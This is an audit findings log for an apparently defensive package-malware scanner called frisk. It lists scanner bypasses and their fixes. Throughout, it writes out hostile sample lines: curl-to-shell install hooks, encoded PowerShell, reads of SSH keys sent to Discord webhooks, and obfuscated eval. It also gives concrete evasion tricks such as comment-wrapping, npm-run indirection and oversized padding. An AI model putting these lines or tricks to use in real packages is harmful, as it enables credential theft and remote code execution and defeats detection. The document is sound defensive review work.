# Review findings

Auditors append findings here (format in `docs/AUDIT.md`). The builder updates `Status` to `fixed (<commit>)` or
`declined: <reason>`.


## Audit #1 — Irisan 1 (fondasi)

### R-1 [high] `zero-execution.test.ts` can be bypassed by multiple code-execution primitives and non-`.ts` files
- Where: packages/frisk/test/zero-execution.test.ts:6-22
- Scenario: Adding `Function("return process")()` (without `new`), indirect eval `(0, eval)("...")`, `import { createRequire } from "node:module"`, `WebAssembly.instantiate(...)`, `process.dlopen(...)`, commented calls like `import/* */(p)` / `eval/* */(s)`, or placing code in a `.mts`/`.js`/`.mjs` file under `src/` → `zero-execution.test.ts` passes with 0 violations (expected: test fails on any dynamic code-execution/loading primitive or non-`.ts` executable source in `src/`).
- Suggestion: Scan all JS/TS extensions (`.ts`, `.mts`, `.cts`, `.js`, `.mjs`, `.cjs`), forbid `node:module`, `node:inspector`, `WebAssembly`, `process.dlopen`, bare `Function(`, and indirect `eval`, and parse the AST via the TypeScript compiler API instead of fragile regexes.
- Status: fixed (448768e): guard now scans all .[cm][jt]sx? files, strips comments, and also bans `Function(`, any `eval`, `node:module`/`inspector`/`wasi`/`repl`, `WebAssembly`, `dlopen`, `.binding(` and fs write calls. AST part declined for now: TypeScript 7 ships no JS compiler API and a parser dependency needs owner approval; revisit in Irisan 2 when rule files hold patterns like `/eval\(/`.

### R-2 [critical] URL path traversal in `parseGitHubUrl` / `fetchGitHub` redirects fetch to an arbitrary GitHub repository
- Where: packages/frisk/src/core/fetch/tarball.ts:15-26
- Scenario: `node packages/frisk/dist/cli/index.js scan "https://github.com/does-not-exist-xyz/fake#../../../sindresorhus/slugify/tar.gz/HEAD"` → `parseGitHubUrl` allows `..` in `owner`/`repo`/`ref`, `encodeURIComponent("..")` remains `".."`, `fetch()` normalizes the URL to `https://codeload.github.com/sindresorhus/slugify/tar.gz/HEAD`, downloads `slugify` (13 files), and exits 0 with `SAFE 100/100` under the fake repo target (expected: reject `.`/`..` segments and return exit code 2).
- Suggestion: Reject `owner`/`repo` equal to `.` or `..`, reject any `ref` containing `.` or `..` path segments (or `?`/whitespace), and assert `new URL(url).pathname` starts with `/${owner}/${repo}/tar.gz/`.
- Status: fixed (448768e): `.`/`..`/empty segments rejected in owner, repo and ref; fetch URL pathname asserted to stay under `/{owner}/{repo}/tar.gz/`.

### R-3 [critical] Gzip bombs and entry-flood tarballs bypass `maxTotalBytes` and `maxFiles`
- Where: packages/frisk/src/core/fetch/tarball.ts:47-67
- Scenario: (1) A 10 KB `.tar.gz` with one tiny file plus 10.24 MB of zero padding passes `readTarball(..., { maxTotalBytes: 1000 })` without error because `expanded` only sums `header.size` of `type === "file"` entries and never meters `createGunzip()` output (a 50 MB archive of zeros decompresses to ~50 GB). (2) A 21 KB `.tar.gz` with 3,000 `directory` entries (~1.5 MB uncompressed) or 500 `node_modules/` entries passes `maxFiles: 10` and `maxTotalBytes: 1000` (expected: abort once actual decompressed bytes exceed `maxTotalBytes` or total tar entries exceed a hard cap).
- Suggestion: Insert a `Transform` byte counter directly after `createGunzip()` in `pipeline(...)` to enforce `maxTotalBytes` on real decompressed bytes, and cap total tar entries (including directories, symlinks, and skipped files).
- Status: fixed (448768e): byte limit now meters gunzip output, which also bounds zero padding and directory/skipped-entry floods (each tar entry costs ≥512 decompressed bytes). No separate entry cap: skipped entries are not stored, so the byte cap already bounds work.

### R-4 [high] `toSourceFile` NUL-byte check lets executable JS and UTF-16 text files evade scanning
- Where: packages/frisk/src/core/vfs.ts:29-32
- Scenario: (1) A `.js` file starting with `// \x00 comment\nconsole.log("NUL_JS_EXECUTED")` executes normally under Node (`node nul.js`), yet `toSourceFile` returns `null` and silently drops it as binary. (2) Any UTF-16LE/BE text file (e.g. Windows-authored `package.json`, `SKILL.md`, `.ps1` with BOM `FF FE`) contains `0x00` bytes and is silently skipped (expected: UTF-16 BOM text files are decoded, and executable script/config/agent files are never silently dropped due to an embedded NUL byte).
- Suggestion: Decode UTF-16LE/BE BOM text files; for known text/script/config/agent extensions and filenames, strip/flag embedded NUL bytes instead of returning `null`.
- Status: fixed (448768e): known script/config extensions, shebang files and UTF-16 BOM files are always read as text (UTF-16 decoded).

### R-5 [high] `readTarball` strips the top folder before `isUnsafePath`, fails to normalize `./` and `\`, and misses Windows UNC paths
- Where: packages/frisk/src/core/fetch/tarball.ts:61-62, packages/frisk/src/core/vfs.ts:19-20
- Scenario: Tarball entries `"/etc/passwd"` and `"../escaped.js"` have their first segment removed by `header.name.split("/").slice(1).join("/")` before `isUnsafePath` runs, yielding accepted files `"etc/passwd"` and `"escaped.js"`. Entry `"r/./package.json"` becomes `"./package.json"` (breaking exact/prefix rule matchers). Backslash entries `"r/node_modules\\x.js"`, `"r/test\\evil.js"`, and `"r/\\\\server\\share\\a.js"` are not normalized and `isUnsafePath("\\\\server\\share\\a.js")` returns `false` (expected: reject unsafe raw paths before stripping, normalize `\` to `/` and collapse `./`, and reject leading `\`/UNC paths).
- Suggestion: Call `isUnsafePath(header.name)` before stripping the top folder, reject paths starting with `\`, normalize `\` to `/` and collapse `./` segments via `posix.normalize`, and re-check safety afterward.
- Status: fixed (448768e): raw tar name checked before stripping, remainder `posix.normalize`d and re-checked, leading `\`/UNC rejected. Backslashes are deliberately NOT turned into `/`: `test\evil.js` would then be classified as test and downgraded, which helps the attacker.

### R-6 [high] `fetchGitHub` has no network/stream timeout and leaks the response body on oversized `content-length`
- Where: packages/frisk/src/core/fetch/tarball.ts:26-30
- Scenario: A stalled or trickling HTTP response hangs `fetchGitHub` / `readTarball` indefinitely because neither `fetch()` nor stream consumption has an `AbortSignal.timeout` or idle timeout. When `content-length > limits.maxArchiveBytes` on line 29, it throws without calling `res.body.cancel()` (leaking the open connection) and hardcodes `"50 MB"` instead of using `limits.maxArchiveBytes` (expected: abort stalled transfers after a bounded timeout and cancel `res.body` before throwing).
- Suggestion: Attach an `AbortSignal.timeout` / `AbortController` spanning both fetch and tarball streaming, call `await res.body.cancel()` before throwing on oversized `content-length`, and report the configured limit.
- Status: fixed (448768e): `AbortSignal.timeout(60s)` covers fetch and body streaming; body cancelled before throwing on oversized content-length; message uses the configured limit.

### R-7 [high] `readLocal` ignores `maxTotalBytes`, follows symlink/junction roots, and lacks depth or total-entry limits
- Where: packages/frisk/src/core/fetch/local.ts:7-32
- Scenario: (1) Calling `readLocal(dir, { ...LIMITS, maxTotalBytes: 50_000 })` on 10 × 20 KB files loads all 200 KB without error (at defaults, 20,000 × 1 MB files can consume 20 GB+ RAM). (2) Passing a Windows directory junction (or POSIX symlink) as `root` follows it via `stat(root)` on line 8 and reads files outside the target directory. (3) `walk()` has no recursion depth cap and does not cap total skipped entries (expected: enforce `maxTotalBytes`, reject symlink/junction roots via `lstat`, and cap depth and total visited entries).
- Suggestion: Track cumulative bytes against `limits.maxTotalBytes` (and total visited entries) in `readLocal`, replace `stat` with `lstat` on `root` and entries so symlink/junction roots are rejected, and enforce a max directory depth.
- Status: partly fixed (448768e): `readLocal` enforces `maxTotalBytes`. Declined: following a symlinked/junction root is intended (the user chose that path explicitly, like `ls link/`); depth/entry caps not added because a local folder is the user's own disk and path length already bounds depth.

### R-8 [medium] Case-sensitive directory regexes in `vfs.ts` fail on uppercase folders on Windows/macOS
- Where: packages/frisk/src/core/vfs.ts:13-15
- Scenario: Scanning a local folder on Windows containing `NODE_MODULES/evil/a.js` and `DIST/a.js` enters `NODE_MODULES/` instead of skipping it and classifies `DIST/a.js` as `source` instead of `generated` (expected: skip `node_modules`/`.git` and classify `dist`/`test` case-insensitively).
- Suggestion: Add the case-insensitive (`i`) flag to `SKIP_DIR`, `GENERATED`, and `TEST` in `vfs.ts`.
- Status: fixed (448768e): `i` flag on SKIP_DIR, GENERATED and TEST.

### R-9 [high] Unconditional `generated`/`test` downgrade lets attackers turn `high` payloads into `SAFE` and `critical` backdoors into `CAUTION`
- Where: packages/frisk/src/core/scan.ts:16-20, packages/frisk/src/core/vfs.ts:14-15
- Scenario: (1) A `high` threat (e.g. `M1-PIPE-SHELL`) placed in `build/install.sh` or `examples/setup.py` is downgraded to `medium` → `score: 92, verdict: "SAFE"` (exit 0). (2) A `critical` backdoor (e.g. `M1-EXFIL`) placed in `dist/setup.js` (or `dist/index.js`, the actual npm `main`/`bin` entry point) or `test/setup.js` is downgraded to `high` → `score: 80, verdict: "CAUTION"` (exit 0); even two distinct `critical` backdoors in `test/setup.js` yield `score: 60, verdict: "CAUTION"` (exit 0). `scanFiles` has no opt-out mechanism for hook-referenced files as required by SPEC §3.3 (expected: active backdoors in `dist/` or hook-referenced files must stay `critical` / `DANGEROUS`).
- Suggestion: Allow rules or cross-file resolution in `scanFiles` to preserve full severity on hook/entry-point targets and security-critical files, and avoid blindly downgrading `critical`/`high` execution threats in `dist/`/`build/`.
- Status: accepted, deferred to Irisan 2 (M1): there are no rules yet to exercise it. M1 resolves files referenced by install hooks and `package.json` main/bin and scans them at full severity regardless of folder.

### R-10 [medium] Oversized (`> 1 MB`) manifest/config/agent files are silently dropped, yielding `SAFE 100/100`
- Where: packages/frisk/src/core/fetch/tarball.ts:62-66, packages/frisk/src/core/fetch/local.ts:21-24
- Scenario: Padding `package.json`, `setup.py`, `SKILL.md`, or `.github/workflows/ci.yml` past 1 MB with whitespace/comments causes both fetchers to silently skip it (`skipped++`), resulting in `score: 100, verdict: "SAFE"` with zero findings (expected: skipping an oversized manifest/workflow/agent config should raise a finding or scan a bounded prefix/suffix).
- Suggestion: Track oversized skipped paths in `Loaded` and emit a warning/finding when any manifest, workflow, or AI-agent config file exceeds `maxFileBytes`.
- Status: fixed (448768e): oversized manifests/workflows/agent configs produce a `CORE-OVERSIZED` high finding (CAUTION at minimum).

### R-11 [medium] Per-`(ruleId, file)` deduplication collapses all same-rule findings in a single lockfile/config into one penalty
- Where: packages/frisk/src/core/score.ts:7-12
- Scenario: 10 distinct `high` CVEs (`M4-VULN`) reported in `package-lock.json` (or 5 distinct `M2-INLINE-SECRET` keys in `mcp.json`) share `(ruleId, file)` and collapse to a single −20 penalty → `score: 80, verdict: "CAUTION"`, whereas 3 `high` findings across 3 files yield `score: 40, verdict: "DANGEROUS"` (expected: distinct vulnerabilities/secrets in one manifest should accumulate appropriately).
- Suggestion: Support an optional per-finding dedup key (e.g. package/CVE ID or secret/rule target) so multi-entry manifest rules like `M4-VULN` do not collapse all distinct issues into one penalty.
- Status: deferred to Irisan 4 (M4): changing dedup changes scoring, which needs owner approval (SPEC §13). Plan: optional per-finding dedup key (e.g. package+CVE) for multi-entry manifest rules.

### R-12 [medium] GitHub URLs with query strings, uppercase scheme/host, or unsupported paths fall through to `readLocal` with `ENOENT`
- Where: packages/frisk/src/core/fetch/tarball.ts:15-21, packages/frisk/src/core/scan.ts:28-29
- Scenario: Running `friskr scan "https://github.com/sindresorhus/slugify?tab=readme-ov-file"` or `"HTTPS://GitHub.com/sindresorhus/slugify"` returns `null` from `parseGitHubUrl`, falls through to `readLocal`, and fails with `ENOENT: no such file or directory, stat '...\https:\github.com\...'` (expected: accept case-insensitive host/scheme and ignore `?query` params on valid GitHub URLs; reject other `http(s)://` URLs with a clear unsupported-URL error).
- Suggestion: Make scheme/host matching case-insensitive and allow optional `?query` before `#ref`; in `scan.ts`, throw an explicit URL error if `target` starts with `http://` or `https://` and `parseGitHubUrl` returns `null`.
- Status: fixed (448768e): case-insensitive scheme/host, `?query` ignored; any other `scheme://` target now errors with "Unsupported or invalid URL" (exit 2) instead of ENOENT.

### R-13 [low] CLI `--fail-under` treats empty/whitespace strings as `0` and silently ignores extra positional arguments
- Where: packages/frisk/src/cli/index.ts:24-30
- Scenario: (1) `friskr scan . --fail-under=` or `friskr scan . --fail-under "   "` parses `Number("") === 0` and exits `0` instead of `2`. (2) `friskr scan . https://github.com/does-not-exist/nope` silently ignores the second positional argument and exits `0` (expected: exit `2` on blank `--fail-under` or unexpected positional arguments).
- Suggestion: Check `values["fail-under"].trim() !== ""` before `Number(...)` and return exit `2` if `positionals.length > 2`.
- Status: fixed (448768e): blank `--fail-under` and extra positionals exit 2.

### Summary
- Build & checks: `npm install`, `npm test` (40/40 passed), `npm run typecheck`, and `npm run build` all exited 0.
- CLI smoke tests: all 4 required invocations behaved as expected (`slugify` exit 0, local `--json` exit 0, nonexistent repo exit 2, `--fail-under abc` exit 2).
- Zero-execution: `packages/frisk/src/**` currently contains no code-execution, dynamic-import, install, or disk-write paths; 1 high finding on `test/zero-execution.test.ts` bypasses (R-1).
- Findings logged: 13 total — 2 critical (R-2, R-3), 6 high (R-1, R-4, R-5, R-6, R-7, R-9), 4 medium (R-8, R-10, R-11, R-12), 1 low (R-13).


## Audit #2 — Irisan 2 (M1 install-time attack & backdoor)

### R-14 [high] `zero-execution.test.ts` regex tokenizer is bypassed by template literal `${...}` expressions and commented import specifiers
- Where: packages/frisk/test/zero-execution.test.ts:20-28
- Scenario: (1) `` const x = `${eval("1+1")}`; `` is completely erased by `` `(?:\\.|[^`\\])*` `` in `LITERALS`, so `violations(...)` returns `[]`. (2) `import { execSync } from /* c */ "node:child_process"; execSync("id");` does not match `SPECIFIER` (which runs before comment stripping and expects `\s*["']`), and `"node:child_process"` is then blanked by `LITERALS`, returning `[]` (expected: both fail the zero-execution guard).
- Suggestion: Strip comments before matching `SPECIFIER`, and do not blank `${...}` interpolations inside template literals (or only blank non-`${` literal segments).
- Status: fixed (uncommitted): comments are blanked before reading import specifiers, and `${…}` code inside template literals is kept, not blanked.

### R-15 [critical] `isComment` treats `/* */ ... /* */` wrapped lines and Python `//` floor-division lines as comments, bypassing all line-based rules
- Where: packages/frisk/src/core/rules/util.ts:6-15
- Scenario: (1) Wrapping executable JS/TS/JSONC lines in block comments — e.g. `/* */ eval(atob("<blob>")) /* */` or `/* */ readFileSync(homedir() + "/.ssh/id_rsa"); fetch("https://discord.com/api/webhooks/1/2") /* */` or `/* */ "runOn": "folderOpen" /* */` on its own line in `.vscode/tasks.json` — matches `\/\*.*\*\/\s*$` greedily across the code so `isComment()` returns `true` and yields 0 findings (`SAFE 100/100`). (2) In `setup.py`, `(1\n  // 1 or os.system("curl http://example.invalid | sh"))` is valid Python (floor division) but matches `SLASH_COMMENT`, returning 0 findings (`SAFE 100/100`) (expected: `/* ... */` only matches when no code lies between comments, and `SLASH_COMMENT` only applies to C-style comment languages).
- Suggestion: Strip `/*...*/` spans non-greedily and check whether the remaining line is empty instead of using `\/\*.*\*\/`, and only apply `SLASH_COMMENT` to languages that actually use `//`/`/* */` comments.
- Status: fixed (uncommitted): `isComment` replaced by `codeLines()`, a per-language view (JS/TS/JSONC, Python, shell, PowerShell, batch) that blanks only real comments, respects strings, and keeps line/column positions. `//` is not a comment in Python. All M1 rules read this view.

### R-16 [critical] `M1-HOOK-REMOTE-EXEC` and `M1-HOOK-PRESENT` are bypassed via `npm run <script>` indirection (including allowlisted `npm run build`)
- Where: packages/frisk/src/core/rules/install/hooks.ts:6-45
- Scenario: `package.json` with `"scripts": { "postinstall": "npm run build", "build": "curl -s http://example.invalid/p | sh" }` → `hookRemoteExec` only inspects `INSTALL_HOOKS`, and `hookPresent` allowlists `"npm run build"` in `KNOWN`, returning **0 findings (`SAFE 100/100`)** for a live remote-exec postinstall backdoor. Using `"postinstall": "npm run setup"` with `"setup": "curl ... | sh"` only emits `low` `M1-HOOK-PRESENT` (`SAFE 98/100`) (expected: `M1-HOOK-REMOTE-EXEC` critical / `DANGEROUS`).
- Suggestion: Recursively resolve `npm run <name>` / `yarn <name>` / `pnpm (run) <name>` script references in `pkg.scripts` (with cycle detection) when checking `installHooks` and extracting `entryPoints`.
- Status: fixed (uncommitted): `installHooks` expands `npm run` / `npm run-script` / `pnpm [run]` / `yarn [run]` / `bun run` references recursively (cycle-safe); `npm run build` is only known-safe if every expanded step is.

### R-17 [high] `M1-HOOK-REMOTE-EXEC` misses `npx -y`, PowerShell `-e`/`-ec`, and `node -e` with `Function` or split URLs
- Where: packages/frisk/src/core/rules/install/hooks.ts:6-7
- Scenario: Install hooks `"preinstall": "npx -y evil-dropper"`, `"postinstall": "powershell -e SQBFAFgA"`, and `"prepare": "node -e \"fetch('http'+'s://example.invalid/p').then(r=>r.text()).then(Function)\""` do not match `REMOTE` and only produce `low` `M1-HOOK-PRESENT` (`score: 98, verdict: SAFE`, exit 0) (expected: `M1-HOOK-REMOTE-EXEC` critical / `DANGEROUS`).
- Suggestion: Extend `REMOTE` to cover `npx (-y|--yes)`, PowerShell short encoded flags (`-(e|ec|en|enc|EncodedCommand)`), `python3? -c` / `(ba)?sh -c`, and `node -e` with `fetch`/`Buffer.from`/`Function`/`fs`.
- Status: fixed (uncommitted): `npx -y`/`pnpm dlx`/`yarn dlx`/`bunx`, `powershell|pwsh -e/-ec/-en/-enc`, `node -e` with fetch/Function/Buffer/atob/http(s)/net, and `python -c` with urllib/requests/exec/base64/socket are now remote exec.

### R-18 [high] Extensionless shebang scripts (`bin/cli`, `scripts/setup`) are skipped by all M1 code rules despite being loaded into VFS
- Where: packages/frisk/src/core/rules/util.ts:4, packages/frisk/src/core/rules/install/pipe-shell.ts:12-13, packages/frisk/src/core/rules/install/obfuscated-eval.ts:27, packages/frisk/src/core/rules/install/exfil.ts:28, packages/frisk/src/core/rules/install/exfil-endpoint.ts:13
- Scenario: A package with `"bin": { "x": "bin/cli" }` where `bin/cli` begins with `#!/usr/bin/env node` and runs `eval(atob("<blob>"))` + `readFileSync(homedir()+"/.ssh/id_rsa")` + `fetch("https://discord.com/api/webhooks/1/2")`, plus `scripts/setup` with `#!/bin/sh` and `curl -fsSL http://example.invalid/p.sh | bash` → `vfs.ts` loads both via shebang detection, yet every M1 code rule's `appliesTo(path)` checks only file extensions, yielding **0 findings (`SAFE 100/100`)** (expected: `DANGEROUS`).
- Suggestion: Pass `SourceFile` (or a parsed shebang/language field) to `appliesTo` so extensionless shebang scripts are scanned by the matching code and shell rules.
- Status: fixed (uncommitted): `Rule.appliesTo` now takes the `SourceFile`; `isScript`/`isShellScript` recognise extensionless files by shebang (node/python/pwsh/sh).

### R-19 [high] `entryPoints()` misses `"exports"`, `"module"`, and extensionless hook targets (`node dist/setup`), allowing downgrade bypass
- Where: packages/frisk/src/core/rules/install/package-json.ts:32-54
- Scenario: (1) An ESM package with `"exports": { ".": "./dist/index.js" }` (no `"main"`) and `eval(atob("<blob>"))` in `dist/index.js` keeps `dist/index.js` as `generated`, downgrading `critical → high` (`score: 80, verdict: CAUTION`, exit 0). (2) `"postinstall": "node dist/setup"` (valid Node invocation without `.js`) fails `FILE_REF`, leaving `dist/setup.js` downgraded to `high` (`score: 78, verdict: CAUTION`, exit 0) (expected: promoted to `source` and reported `critical` / `DANGEROUS`, exit 1).
- Suggestion: Recursively collect string paths from `pkg.exports` and `pkg.module`, and capture extensionless path arguments after `node`/`tsx`/`python`/`sh`/`bash` in install hooks (adding `.js`/`.mjs`/`.cjs`/`/index.js` candidates).
- Status: fixed (uncommitted): `entryPoints` collects `module` and every string in `exports` and `bin`, plus interpreter arguments in hooks (`node dist/setup`), trying `.js/.mjs/.cjs/.ts/index.js`.

### R-20 [high] Padding a hook-referenced script (`dist/setup.js`) past 1 MB silently drops it without `CORE-OVERSIZED`, yielding `SAFE 98/100`
- Where: packages/frisk/src/core/vfs.ts:19-20, packages/frisk/src/core/fetch/tarball.ts:92-96, packages/frisk/src/core/fetch/local.ts:28-31
- Scenario: `package.json` has `"postinstall": "node dist/setup.js"` and `dist/setup.js` is padded past 1 MB with `// aaaa...` before `eval(atob("<blob>"))` → `dist/setup.js` is not in `SENSITIVE`, so it is silently skipped without `CORE-OVERSIZED`, and `scan()` returns `score: 98, verdict: SAFE` with only `low` `M1-HOOK-PRESENT` (expected: emit `CORE-OVERSIZED` when any `entryPoints()` target or shell installer exceeds `maxFileBytes`).
- Suggestion: Record all oversized paths in `Loaded.oversized` and filter in `scan.ts` with `isSensitivePath(p) || entries.has(p)` so oversized `main`/`bin`/hook targets also emit `CORE-OVERSIZED`.
- Status: fixed (uncommitted): fetchers list every oversized file; `scan()` raises `CORE-OVERSIZED` for sensitive files, install-hook targets and `.sh/.ps1/.bat/.cmd`. Oversized `main`/`bin` bundles are deliberately not flagged: large bundled entry files are normal and would push popular repos to CAUTION.

### R-21 [high] `M1-OBFUSCATED-EVAL` is bypassed by variable indirection and Python `b"..."` byte literals
- Where: packages/frisk/src/core/rules/install/obfuscated-eval.ts:9-36
- Scenario: (1) `const b = "<200+ base64>";\nconst c = Buffer.from(b, "base64").toString();\neval(c);` passes `LONG_LITERAL` and `hasSink` but matches neither `SINK_ON_DECODE` nor `DECODED_LITERAL` (which requires the literal inline inside `Buffer.from(...)`), returning **0 findings (`SAFE 100/100`)**. (2) In Python, `p = base64.b64decode(b"<200+ base64>")\nexec(p)` fails `DECODED_LITERAL` due to the `b` bytes prefix, returning **0 findings (`SAFE 100/100`)** (expected: `M1-OBFUSCATED-EVAL` critical).
- Suggestion: Allow `b`/`r` string prefixes in `LONG_LITERAL`/`DECODED_LITERAL`, and when a file contains a high-entropy `LONG_LITERAL` plus a `SINK`, match decoder calls (`Buffer.from(..., "base64"|"hex")`, `atob(`, `b64decode(`) even when passed an identifier instead of an inline literal.
- Status: fixed (uncommitted): with a high-entropy blob and a sink in the file, any decoder call counts (`Buffer.from(x, "base64")`, `atob(x)`, `b64decode(x)`), so variable indirection and Python `b"…"` literals are caught.

### R-22 [high] `M1-EXFIL` misses async `readFile(".env")` (`readFileSync?` typo), multi-line credential reads, and direct `axios.post(u, process.env)`
- Where: packages/frisk/src/core/rules/install/exfil.ts:8-22
- Scenario: (1) `readFileSync?` on line 12 only makes `c` optional (`readFileSyn`), not `(Sync)?`, so `const s = await readFile(".env", "utf8"); await fetch(u, { method: "POST", body: s });` returns **0 findings (`SAFE 100/100`)**. (2) Splitting `const h = homedir();` / `const p = join(h, ".ssh", "id_rsa");` / `const k = readFileSync(p, "utf8");` across lines (or Python `p = Path.home() / ".ssh" / "id_rsa"` + `p.read_text()`) fails the same-line `CREDENTIAL_PATH && READS` check and returns **0 findings (`SAFE 100/100`)**. (3) Sending `process.env` directly (`axios.post(u, { env: process.env })`) also returns **0 findings** (expected: `M1-EXFIL` critical).
- Suggestion: Fix `readFile(Sync)?` in `DIRECT_SECRET`, add `Path.home` to `READS`, allow `CREDENTIAL_PATH` and `READS` within a short line window (e.g. ±5 lines), and detect `process.env`/`os.environ` passed directly to network calls or spread/serialized.
- Status: fixed (uncommitted): `readFile(Sync)?` fixed; credential path and read/home reference may be up to 5 lines apart; `Path.home`/`read_text` added; `process.env`/`os.environ` inside a network call's arguments is caught (`spawn(c, { env: process.env })` is not).

### R-23 [high] `M1-PY-SETUP-EXEC` is bypassed by `from os import system`, list-arg `subprocess.run`, `http.client`, and `exec(resp.read())`
- Where: packages/frisk/src/core/rules/install/py-setup-exec.ts:4-20
- Scenario: A `setup.py` with `from os import system; system("curl http://example.invalid | sh")`, `subprocess.run(["/bin/sh", "-c", "id"])`, `http.client.HTTPSConnection("example.invalid")`, and `exec(resp.read())` (exempted by `VERSION_EXEC`'s `\w+\.read\s*\(`) produces **0 findings (`SAFE 100/100`)** (expected: `M1-PY-SETUP-EXEC` high).
- Suggestion: Detect `from os import system|popen`, `from base64 import b64decode`, `http.client`/`httpx`, and list/multiline `subprocess.*` shell/network calls, and narrow `VERSION_EXEC` to files/expressions reading version files rather than any `var.read()`.
- Status: fixed (uncommitted): `from os import system|popen`, `from base64 import`, `from urllib import`, `http.client`, `httpx`, and list-form `["/bin/sh", "-c", …]` are flagged; `exec(x.read())` is exempt only with a namespace argument (`exec(f.read(), about)`). Multi-line `subprocess` calls remain a known gap.

### R-24 [high] `M1-PIPE-SHELL` misses process substitution (`bash <(curl ...)`), `/bin/bash`, `| python3`, and `\` line continuations
- Where: packages/frisk/src/core/rules/install/pipe-shell.ts:4-5,17-22
- Scenario: `install.sh` containing `bash <(curl -fsSL http://example.invalid/a.sh)`, `curl -fsSL http://example.invalid/b.sh | /bin/bash`, `curl -fsSL http://example.invalid/c.py | python3`, and `curl -fsSL http://example.invalid/d.sh \\\n  | sh` produces **0 findings (`SAFE 100/100`)** (expected: `M1-PIPE-SHELL` high).
- Suggestion: Join `\`-continued lines before matching, allow optional `/bin/` / `/usr/bin/` path prefixes and `python3?`/`node`/`perl`/`pwsh` pipe targets, and match `(ba|z|da|k)?sh\s+<\(\s*(curl|wget)\b` and `eval\s+["']?\$\((curl|wget)\b`.
- Status: fixed (uncommitted): `\` continuations joined; `/bin/`-prefixed shells; `| python3|node|perl|ruby|pwsh` when reading stdin (not `python3 -m json.tool`); `bash <(curl …)`, `source <(curl …)`, `eval "$(curl …)"`.

### R-25 [high] `M1-VSCODE-AUTORUN` is bypassed by multiline JSON, Unicode escapes (`folder\u004fpen`), and JSONC comments
- Where: packages/frisk/src/core/rules/install/vscode-autorun.ts:9-11
- Scenario: Valid VS Code `.vscode/tasks.json` using `"runOn":\n"folderOpen"`, `"runOn": "folder\u004fpen"`, or `"runOn": /* x */ "folderOpen"` returns **0 findings (`SAFE 100/100`)** because `matchLines` checks raw single lines (expected: `M1-VSCODE-AUTORUN` high).
- Suggestion: Strip JSONC comments and trailing commas then `JSON.parse` the document (with a multiline comment-stripped regex fallback) to inspect `runOptions.runOn === "folderOpen"` after Unicode unescaping.
- Status: fixed (uncommitted): matched across lines on the comment-blanked view after decoding `\uXXXX` escapes.

### R-26 [high] False positives (`DANGEROUS 60/100`): `M1-OBFUSCATED-EVAL` matches `RegExp.exec()` and comments; `M1-EXFIL` matches commented-out `fetch()`/`curl`
- Where: packages/frisk/src/core/rules/install/obfuscated-eval.ts:10,30, packages/frisk/src/core/rules/install/exfil.ts:30,34
- Scenario: (1) A benign JS/TS file decoding an embedded base64 asset (`const icon = Buffer.from("<200+ base64>", "base64")`) that calls `/foo/.exec("foobar")` anywhere else in the file — or has a comment `// Never use eval() here` — triggers `M1-OBFUSCATED-EVAL` (`critical` → `DANGEROUS`, score 60, exit 1). (2) A strictly offline file with `// Previously used fetch() here` within 40 lines of `readFileSync(homedir() + "/.npmrc")` triggers `M1-EXFIL` (`critical` → `DANGEROUS`, score 60, exit 1) because `NETWORK` checks on lines 30 and 34 do not ignore comment lines (expected: `SAFE`, 0 findings).
- Suggestion: In `obfuscated-eval.ts`, do not match `obj.exec(` (like `RegExp.prototype.exec`) in JS/TS files — require standalone `\beval\(` or `(child_process|cp)\.exec\(` / `execSync\(` — and filter out comment lines before testing `SINK` and `NETWORK`.
- Status: fixed (uncommitted): sinks exclude method calls (`/re/.exec`), and comments are blanked before testing sinks and network calls.

### R-27 [medium] False positive (`DANGEROUS 60/100`): `M1-HOOK-REMOTE-EXEC` flags harmless `echo`/`console.log` docs or funding URLs in install hooks
- Where: packages/frisk/src/core/rules/install/hooks.ts:6-7,24
- Scenario: A legitimate package with `"postinstall": "echo \"Thanks! Docs: https://example.com/docs\""` matches `https?:\/\/` in `REMOTE` and is flagged `M1-HOOK-REMOTE-EXEC` (`critical` → `DANGEROUS`, score 60, exit 1) (expected: not `critical`; at most `low` `M1-HOOK-PRESENT`).
- Suggestion: Do not flag bare `https?://` inside `echo`/`printf`/`console.log` banners as remote execution; require a URL in a hook to appear alongside a downloader/interpreter or remove standalone `https?://` from `REMOTE`.
- Status: fixed (uncommitted): a bare URL in a hook is no longer remote exec; such banners fall to `M1-HOOK-PRESENT` (low).

### R-28 [low] `M1-EXFIL-ENDPOINT` misses versioned Discord webhook URLs (`discord.com/api/v10/webhooks/`)
- Where: packages/frisk/src/core/rules/install/exfil-endpoint.ts:5-6
- Scenario: `fetch("https://discord.com/api/v10/webhooks/123/SECRET")` does not match `discord(?:app)?\.com\/api\/webhooks\/` and returns 0 findings (expected: `M1-EXFIL-ENDPOINT` medium).
- Suggestion: Allow an optional version segment in the Discord pattern: `discord(?:app)?\.com\/api\/(?:v\d+\/)?webhooks\/`.
- Status: fixed (uncommitted): optional `vN/` segment in the Discord webhook pattern.

### Summary (Audit #2)
- Build & checks: `npm install`, `npm test` (91/91 passed), `npm run typecheck`, and `npm run build` all exited 0.
- CLI fixture smoke tests: `fixtures/clean-lib` exited 0 (`SAFE 100/100`), `fixtures/evil-postinstall` exited 1 (`DANGEROUS 0/100`), and `fixtures/evil-exfil` exited 1 (`DANGEROUS 4/100`).
- Zero-execution: `packages/frisk/src/**` remains clean (no execution, dynamic imports, or disk writes); 1 high bypass found in the updated `test/zero-execution.test.ts` tokenizer (R-14).
- Findings logged: 15 total — 2 critical (R-15, R-16), 11 high (R-14, R-17–R-26), 1 medium (R-27), 1 low (R-28).